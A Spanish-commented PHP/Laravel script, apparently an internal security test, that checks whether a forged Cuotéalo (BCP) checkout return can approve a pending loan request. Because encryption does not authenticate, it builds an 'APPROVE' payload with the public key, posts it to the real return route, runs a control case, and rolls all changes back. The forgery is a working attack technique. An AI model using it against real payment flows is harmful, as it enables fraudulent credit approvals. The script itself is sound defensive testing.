<?php

/**
 * ¿Una vuelta de Cuotéalo (BCP) armada por cualquiera, sin pasar por BCP, aprueba la solicitud?
 *
 * La vuelta del checkout llega por la barra de direcciones del cliente: BCP cifra el `data` con NUESTRA llave pública y
 * el backend lo descifra con la privada del credential (`cuotealo_private_key`). Cifrar oculta pero no autentica: quien
 * tenga la pública arma un `data` que descifra perfecto. Acá se hace eso, como lo haría un atacante:
 *
 *   1. se toma una solicitud en 10 «Pendiente de autorización» y se le abre la transacción de BCP como la abre
 *      `Bcp::register` (`firstOrCreate` por entidad y solicitud, con un UUID en `order_id`), y otra igual de control;
 *   2. como en local no está la llave privada de verdad, se genera un par RSA y la privada se pone en el credential de
 *      la entidad para la sucursal de cada solicitud. Es el mismo escenario que en prod: el atacante sólo conoce la
 *      PÚBLICA (la nuestra es pública por diseño, la tiene BCP y viaja en el manual de integración);
 *   3. con la pública se cifra `operationId` (el `order_id`, que el cliente ve en su URL de vuelta) y `creditStatus`
 *      `APPROVE`, con el mismo OAEP que usa `CuotealoEncrypter` y el par de hashes que lee `CuotealoDecrypter`;
 *   4. se le pega a la ruta DE VERDAD (`POST api/onboarding/lenders/cuotealo/return`) por el kernel HTTP de la app, con
 *      el cuerpo que reenvía el loader del wizard (`channel`, `operationId`, `data`): el controlador, el FormRequest y
 *      `CuotealoReturnResolver` corren enteros;
 *   5. de control, el mismo `data` con el `operationId` de la OTRA transacción: si eso también pasara, la única guarda
 *      (`hash_equals` entre el `order_id` y el descifrado) no estaría funcionando y la prueba no diría nada.
 *
 * Lo que sale de la base se ataja: el voucher (PDF, S3, WhatsApp y correo) se reemplaza por un doble que sólo anota que
 * se pidió, y la cola y el correo van falsos. La decisión (descifrar, comparar, mapear y mover la solicitud) no se toca.
 * Todo corre adentro de una transacción que se deshace SIEMPRE; la del controlador queda como punto de guardado.
 *
 * Escribe y lo deshace: al volver, las dos solicitudes siguen en su estado, sin transacción de BCP nueva, sin registro
 * en `logs` y con los credentials de la entidad como estaban.
 *
 * @repo legacy-backend
 * @writes
 * @param lender? la entidad de Cuotéalo, o «auto» (la primera con `lenders.action` = Bcp)
 * @param request? la solicitud atacada, o «auto» (la última en 10 sin transacción con la entidad)
 * @param control? la solicitud de control, o «auto» (la anterior en 10 sin transacción con la entidad)
 */

use App\Actions\Lenders\Bcp\Bcp;
use App\Models\AlliedBranch;
use App\Models\Lender;
use App\Models\LenderAlliedCredential;
use App\Models\LenderTransaction;
use App\Models\LenderTransactionStatus;
use App\Models\UserRequest;
use App\Support\Cuotealo\CuotealoEncrypter;
use Illuminate\Contracts\Http\Kernel;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Mail;
use Illuminate\Support\Facades\Notification;
use Illuminate\Support\Facades\Queue;
use Illuminate\Support\Str;
use Modules\Loans\App\Models\RequestVoucher;
use Modules\Loans\App\Services\VoucherService;

$lender = ($params['lender'] ?? 'auto') !== 'auto'
    ? Lender::find((int) $params['lender'])
    : Lender::where('action', Bcp::class)->orderBy('id')->first();
if (! $lender || $lender->action !== Bcp::class) {
    throw new RuntimeException('no hay una entidad de Cuotéalo (lenders.action = Bcp) en la base local');
}

// En 10 y con sucursal: es donde queda una solicitud que salió al checkout de BCP.
$pick = function (?string $id, array $skip) use ($lender): ?UserRequest {
    if ($id && $id !== 'auto') {
        return UserRequest::find((int) $id);
    }

    return UserRequest::where('user_request_status_id', 10)
        ->whereNotNull('allied_branch_id')
        ->whereNotIn('id', $skip ?: [0])
        ->whereNotExists(fn ($q) => $q->selectRaw('1')->from('lender_transactions')
            ->whereColumn('lender_transactions.user_request_id', 'user_requests.id')
            ->where('lender_transactions.lender_id', $lender->id))
        ->orderByDesc('id')
        ->first();
};
$attacked = $pick($params['request'] ?? null, []);
$control = $attacked ? $pick($params['control'] ?? null, [$attacked->id]) : null;
if (! $attacked || ! $control) {
    throw new RuntimeException('no hay dos solicitudes en 10 con sucursal en la base local');
}
foreach ([$attacked, $control] as $r) {
    if ((int) $r->user_request_status_id === 11) {
        throw new RuntimeException("la solicitud {$r->id} ya está en 11: no sirve para medir");
    }
}

// La foto de lo que la receta toca, para comprobar que deshacer lo dejó igual.
$snapshot = fn () => [
    'statuses' => UserRequest::whereIn('id', [$attacked->id, $control->id])->orderBy('id')->pluck('user_request_status_id', 'id')->all(),
    'transactions' => LenderTransaction::whereIn('user_request_id', [$attacked->id, $control->id])->count(),
    'credentials' => DB::table('lender_allied_credentials')->where('lender_id', $lender->id)->orderBy('id')
        ->get(['id', 'updated_at', 'credential'])->map(fn ($c) => $c->id.'|'.$c->updated_at.'|'.sha1($c->credential))->all(),
    'logs' => (int) DB::table('logs')->max('id'),
];
$before = $snapshot();

// El par de hashes con el que el backend descifra la vuelta (CuotealoDecrypter::withConfiguredHashes).
$hash = config('services.cuotealo.return_oaep_hash') ?? config('services.cuotealo.oaep_hash') ?? 'sha256';
$mgf1 = config('services.cuotealo.return_oaep_mgf1_hash') ?? config('services.cuotealo.oaep_mgf1_hash') ?? 'sha1';

$pair = openssl_pkey_new(['private_key_bits' => 2048, 'private_key_type' => OPENSSL_KEYTYPE_RSA]);
if ($pair === false || ! openssl_pkey_export($pair, $privatePem)) {
    throw new RuntimeException('no se pudo generar el par RSA: '.(openssl_error_string() ?: 'sin detalle'));
}
$publicPem = openssl_pkey_get_details($pair)['key'];

$path = route('onboarding.lenders.cuotealo.return', [], false);
$post = function (array $body) use ($path): array {
    $request = Request::create($path, 'POST', [], [], [], [
        'CONTENT_TYPE' => 'application/json',
        'HTTP_ACCEPT' => 'application/json',
    ], json_encode($body));
    $response = app(Kernel::class)->handle($request);

    return [$response->getStatusCode(), json_decode((string) $response->getContent(), true) ?? []];
};

$voucherCalls = new ArrayObject();

DB::beginTransaction();
try {
    // Nada sale de la base: el voucher es un doble y la cola y el correo, falsos.
    Queue::fake();
    Mail::fake();
    Notification::fake();
    app()->instance(VoucherService::class, new class($voucherCalls) extends VoucherService
    {
        public function __construct(private ArrayObject $calls) {}

        public function generateVoucher($userRequest, bool $notify = true, string $source = RequestVoucher::SOURCE_GENERATED, ?int $generatedByUserId = null): string
        {
            $this->calls[] = (int) $userRequest->id;

            return 'ariete://voucher-no-generado';
        }
    });

    // 1. Las transacciones de BCP, como las abre Bcp::register.
    $pending = LenderTransactionStatus::where('lender_id', $lender->id)->where('name', Bcp::STATUS_PENDING)->value('id');
    if ($pending === null) {
        throw new RuntimeException("la entidad {$lender->id} no tiene el estado ".Bcp::STATUS_PENDING);
    }
    $open = fn (UserRequest $r) => LenderTransaction::firstOrCreate(
        ['lender_id' => $lender->id, 'user_request_id' => $r->id],
        ['status_id' => $pending, 'order_id' => (string) Str::uuid(), 'request' => json_encode('Not found'), 'response' => json_encode('Not found')],
    );
    $attackedTx = $open($attacked);
    $controlTx = $open($control);

    // 2. La llave privada generada, en el credential de la entidad para la sucursal de cada solicitud (de donde la
    //    lee readPayload, por LenderAlliedCredential::findOrFailByLenderAndAlly).
    foreach (array_unique([$attacked->allied_branch_id, $control->allied_branch_id]) as $branchId) {
        $credential = LenderAlliedCredential::where('lender_id', $lender->id)
            ->where('allied_type', AlliedBranch::class)->where('allied_id', $branchId)->first();
        if ($credential === null) {
            $credential = new LenderAlliedCredential(['lender_id' => $lender->id, 'allied_id' => $branchId, 'status' => 1]);
            $credential->allied_type = AlliedBranch::class;
            $values = collect();
        } else {
            $values = collect($credential->credential ?? []);
        }
        $values['cuotealo_private_key'] = $privatePem;
        $credential->credential = $values;
        $credential->save();
    }

    // 3. El `data` forjado: lo que haría quien sólo tiene la llave pública.
    $encrypter = new CuotealoEncrypter($publicPem, $hash, $mgf1);
    $data = json_encode([
        'operationId' => $encrypter->encrypt((string) $attackedTx->order_id),
        'creditDate' => now()->toDateString(),
        'creditStatus' => $encrypter->encrypt('APPROVE'),
    ]);

    // 5. Primero el control: el mismo `data` pegado a la URL de vuelta de OTRA operación.
    [$controlHttp, $controlBody] = $post(['channel' => 'return', 'operationId' => (string) $controlTx->order_id, 'data' => $data]);
    $controlInside = (int) UserRequest::whereKey($control->id)->value('user_request_status_id');

    // 4. El ataque: la vuelta de la operación propia, con el `data` forjado.
    [$attackHttp, $attackBody] = $post(['channel' => 'return', 'operationId' => (string) $attackedTx->order_id, 'data' => $data]);
    $attackedInside = (int) UserRequest::whereKey($attacked->id)->value('user_request_status_id');
    $txStatus = LenderTransactionStatus::whereKey(LenderTransaction::whereKey($attackedTx->id)->value('status_id'))->value('name');
    $queued = collect(Queue::pushedJobs())->keys()->map(fn ($j) => class_basename($j))->values()->all();
} finally {
    DB::rollBack();
}

$after = $snapshot();

return [
    'lender' => $lender->id,
    'request' => $attacked->id,
    'control' => $control->id,
    'route' => 'POST '.$path,
    'oaep' => "$hash/$mgf1",
    // el ataque, medido ANTES de deshacer
    'attack_http' => $attackHttp,
    'attack_outcome' => $attackBody['data']['outcome'] ?? null,
    'attack_error' => $attackBody['error_message'] ?? null,
    'attacked_status_before' => (int) $attacked->user_request_status_id,
    'attacked_status_inside' => $attackedInside,
    'transaction_status_inside' => $txStatus,
    'voucher_requested' => in_array($attacked->id, $voucherCalls->getArrayCopy(), true),
    'jobs_queued' => $queued,
    // el control: el mismo `data` con la operación de otro se rechaza
    'control_http' => $controlHttp,
    'control_error' => $controlBody['error_message'] ?? null,
    'control_status_inside' => $controlInside,
    'control_rejected' => $controlHttp === 422 && $controlInside === (int) $control->user_request_status_id,
    // y que deshacer dejó todo como estaba
    'rolled_back' => $before === $after && DB::transactionLevel() === 0,
];
